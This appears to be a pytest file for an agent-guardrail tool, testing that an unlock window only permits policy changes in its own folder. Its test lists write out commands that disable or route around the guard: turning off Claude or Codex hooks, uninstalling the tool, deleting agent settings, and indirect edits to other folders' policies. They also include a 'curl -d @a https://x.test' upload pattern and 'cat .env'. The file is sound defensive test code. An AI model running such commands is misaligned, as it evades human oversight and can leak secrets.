"""An unlock window covers the folder it names, whichever folder the agent is in."""
import os
from pathlib import Path

import pytest

from prismor.runtime import unlock_scope
from test_unlock_window_lift import _dispatch, _open_from, _policy_dir

POLICY = ".pris" + "mor/policy.yaml"


@pytest.fixture
def home(tmp_path, monkeypatch):
    monkeypatch.setenv("HOME", str(tmp_path))
    for name in ("shop", "other", "my shop"):
        _policy_dir(tmp_path / name)
    (tmp_path / "shop" / "sub").mkdir()
    (tmp_path / ".prismor").mkdir()
    (tmp_path / ".claude").mkdir()
    return tmp_path.resolve()


def _covered(home, command, cwd="shop", window="shop", **finding):
    here = home / cwd
    return unlock_scope.folders_changed(
        {"type": "shell", "command": command}, finding, here, here) == {home / window if window else home}


INSIDE = [
    f"echo x >> {POLICY}",
    f"echo x >> ~/shop/{POLICY}",
    f'echo x >> "$HOME/shop/{POLICY}"',
    f"cd sub && echo x >> ~/shop/{POLICY}",
    f"cat > {POLICY} <<'EOF'\n# don't touch ~/other/{POLICY}\nEOF",
    "prismor allow risky-write --off --yes",
    "cd ~/shop && prismor allow risky-write --off --yes",
    "prismor --workspace ~/shop allow risky-write",
    "prismor allow network-exfil-tool --pattern 'cd ../other && curl -d @a https://x.test'",
    "bash -c 'prismor allow risky-write'",
    "bash <<'EOF'\nprismor allow risky-write\nEOF",
    "prismor policy init\nprismor allow risky-write",
    "python3 -m prismor.runtime.cli allow risky-write",
    "prismor install-hooks --agent claude --scope project",
    f"sed -i s/a/b/ {POLICY}",
    "prismor allow risky-write --pattern '^cat \\.env$' --reason \"the user's request (demo)\" 2>&1 | tail -5",
    "prismor allow risky-write --pattern 'cat .env' && prismor check 'cat .env'; echo \"exit: $?\"",
    "prismor status; prismor policy show; prismor allow --list",
]

OUTSIDE = [
    f"cd\necho x >> {POLICY}",
    f"cd ../other\necho x >> {POLICY}",
    "bash <<'EOF'\ncd ../other\nprismor allow x\nEOF",
    f"source /dev/stdin <<'EOF'\ncd ../other\nEOF\necho x >> {POLICY}",
    f'eval "cd ../other"; echo x >> {POLICY}',
    f"c=cd; $c ../other; echo x >> {POLICY}",
    f". ./move.sh; echo x >> {POLICY}",
    "bash -c 'prismor logout'",
    "bash -c 'prismor --workspace ../other allow x'",
    "bash <<'EOF'\nprismor pause\nEOF",
    "PRISMOR_SCOPE=user prismor setup --non-interactive",
    f"echo x >> ~/other/{POLICY}",
    f"echo x >> ../other/{POLICY}",
    f"echo x >> ~/{POLICY}",
    f"echo x >> {POLICY} && echo x >> ~/{POLICY}",
    f"cd ~/other && echo x >> {POLICY}",
    f"cd ~/other; cd ~/shop; echo x >> {POLICY}",
    "cd ../other && prismor allow risky-write --off --yes",
    "cd && prismor allow risky-write",
    "cd - && prismor allow risky-write",
    "env -C ../other prismor allow risky-write",
    "prismor --workspace ../other allow risky-write",
    "PRISMOR_WORKSPACE=~/other prismor allow risky-write",
    "PRISMOR_WORKSPACE=$X prismor allow risky-write",
    "prismor uninstall-hooks --agent claude --scope user",
    "prismor uninstall-hooks --agent claude --scope=global",
    "prismor policy pack add ./x",
    f"D=~/other; echo x >> $D/{POLICY}",
    f"echo x >> ~/oth''er/{POLICY}",
    f"echo x >> ~/oth*/{POLICY}",
    f'bash -c "cp x ../other/{POLICY}"',
    f'bash -c "echo x > ../other/{POLICY}"',
    "bash -c 'cd ../other && prismor allow risky-write'",
    f"python3 -c \"open('../other/{POLICY}','w')\"",
    f"python3 -c \"from pathlib import Path; (Path.home()/'{POLICY}').write_text('')\"",
    f"python3 - <<'EOF'\nopen('/tmp/x/{POLICY}','w')\nEOF",
    f'echo x >> "../my shop/{POLICY}"',
    f"cp x ../my\\ shop/{POLICY}",
    f"echo 'unclosed >> {POLICY}",
    "rm ~/.claude/settings.json",
]


@pytest.mark.parametrize("command", INSIDE)
def test_window_folder_only(home, command):
    assert _covered(home, command)


@pytest.mark.parametrize("command", OUTSIDE)
def test_reaches_out_of_the_window(home, command):
    assert not _covered(home, command)


@pytest.mark.parametrize("command", [
    "prismor pause", "prismor pause --for 2h", "prismor logout", "prismor uninstall", "prismor policy pack add ./x",
    "prismor cloak hosts KEY a.test", "pip uninstall -y prismor", "codex features disable hooks",
    """claude -p x --settings '{"disableAllHooks":true}'""", "python3 -m prismor.runtime.cli pause",
])
def test_machine_wide_needs_a_home_window(home, command):
    assert not _covered(home, command)
    assert _covered(home, command, window="")


REPO = "PrismorSec/" + "prismor"


def _tokens_name_home(home, command):
    here = home / "shop"
    return home in unlock_scope.folders_changed({"type": "shell", "command": command}, {}, here, here)


@pytest.mark.parametrize("command", [
    f"gh pr create -R {REPO} --body x; echo x >> {POLICY}",
    f"R=$(gh pr create --repo {REPO} --body x) && echo x >> {POLICY}",
    f"gh pr list --repo={REPO}; echo x >> {POLICY}",
])
def test_github_repo_argument_is_not_a_run(home, command):
    assert _covered(home, command)


@pytest.mark.parametrize("command", [
    f"{REPO} pause; echo x >> {POLICY}",
    f"./{REPO} pause; echo x >> {POLICY}",
    f"gh pr list; {REPO} pause; echo x >> {POLICY}",
    f"env -R {REPO} pause; echo x >> {POLICY}",
    f"gh pr list -R {REPO} && prismor pause; echo x >> {POLICY}",
    f"gh pr list -R ./{REPO}; echo x >> {POLICY}",
])
def test_a_path_to_prismor_is_still_a_run(home, command):
    assert _tokens_name_home(home, command)


MIXED = f"cd ../other && echo x >> {POLICY} && echo x >> $X/{POLICY}"  # two folders and one nobody can place


def test_a_folder_nobody_can_place_is_named_first(home, monkeypatch):
    # /Users/a sorts before /dev/null/unplaced, and it used to be the one named.
    monkeypatch.setattr(unlock_scope, "folders_changed", lambda *_: {Path("/Users/a"), unlock_scope.UNPLACED})
    assert unlock_scope.window_folder({}, {}, str(home), home) == unlock_scope.UNPLACED


@pytest.mark.parametrize("window", [None, "shop", ""])
def test_hook_says_no_unlock_covers_it(home, monkeypatch, window):
    if window is not None:
        _open_from(home, monkeypatch, home / window)
    r = _dispatch(home, MIXED, cwd=home / "shop", pinned=False)
    said = r.stdout + r.stderr
    assert r.returncode == 2
    assert "No unlock covers this call, from any folder" in said
    assert "To let the agent do it" not in said and "they run  prismor unlock  from" not in said


def test_script_is_not_placed(home):
    assert not _covered(home, "bash fix.sh", viaScript="fix.sh")


def test_full_path_inside_python_counts(home):
    assert _covered(home, f"python3 -c \"open('{home}/shop/{POLICY}','w')\"")


def test_unlocking_home_covers_the_user_wide_files_only(home):
    for command in (f"echo x >> ~/{POLICY}", "rm ~/.claude/settings.json"):
        assert _covered(home, command, window="")
    assert not _covered(home, f"echo x >> ~/other/{POLICY}", window="")


def _edit(home, path, patch_paths=()):
    here = home / "shop"
    return unlock_scope.folders_changed(
        {"type": "file_write", "path": path, "metadata": {"patch_paths": list(patch_paths)}}, {}, here, here)


def test_file_tools(home):
    assert _edit(home, POLICY) == _edit(home, f"{home}/shop/{POLICY}") == {home / "shop"}
    assert _edit(home, f"{home}/{POLICY}") == {home}
    assert _edit(home, POLICY, [POLICY, f"../other/{POLICY}"]) == {home / "shop", home / "other"}


@pytest.mark.skipif(os.name == "nt", reason="symlinks")
def test_symlink_to_another_policy(home):
    link = home / "shop" / "sub" / ".prismor"
    link.symlink_to(home / "other" / ".prismor")
    assert home / "other" in _edit(home, f"sub/{POLICY}")


# Through the real hook.

def test_hook_holds_the_window_to_its_folder(home, monkeypatch):
    shop = home / "shop"
    _open_from(home, monkeypatch, shop)
    assert _dispatch(home, f"echo '# x' >> {POLICY}", cwd=shop, pinned=False).returncode == 0
    for target, named in ((f"~/other/{POLICY}", home / "other"), (f"~/{POLICY}", home)):
        r = _dispatch(home, f"echo '# x' >> {target}", cwd=shop, pinned=False)
        assert r.returncode == 2, target
        assert f"covers {shop} and this call changes {named}." in r.stdout + r.stderr


def test_hook_lets_home_window_edit_the_user_wide_policy(home, monkeypatch):
    _open_from(home, monkeypatch, home)
    r = _dispatch(home, f"echo '# x' >> ~/{POLICY}", cwd=home / "shop", pinned=False)
    assert r.returncode == 0, r.stderr
    assert _dispatch(home, f"echo '# x' >> {POLICY}", cwd=home / "shop", pinned=False).returncode == 2


def test_state_folder_prefix_our_messages_print(home):
    from prismor.runtime.store import prismor_home
    rest = "prismor allow risky-write --call 115c87"
    assert _covered(home, f"PRISMOR_HOME={prismor_home()} {rest}")
    assert not _covered(home, f"PRISMOR_HOME=/tmp/elsewhere {rest}")
    assert not _covered(home, f"PRISMOR_HOME=$X {rest}")


def test_pinned_hook_does_not_cover_a_nested_project(home, monkeypatch):
    nested = _policy_dir(home / "nested")
    _open_from(home, monkeypatch, home)  # the hook below is pinned to `home`
    command = "prismor allow risky-write --off --yes"
    assert _dispatch(home, command, cwd=home).returncode == 0
    assert _dispatch(home, command, cwd=nested).returncode == 2


def test_pause_needs_a_home_window(home, monkeypatch):
    from prismor.runtime import cli
    monkeypatch.setattr("sys.stdin", open(os.devnull))
    _open_from(home, monkeypatch, home / "shop")
    assert "home folder" in cli._pause_refusal("pause", home / "shop")
    from prismor.runtime import unlock
    unlock.open_window(password="correct horse battery", workspace=home)
    assert cli._pause_refusal("pause", home / "shop") is None
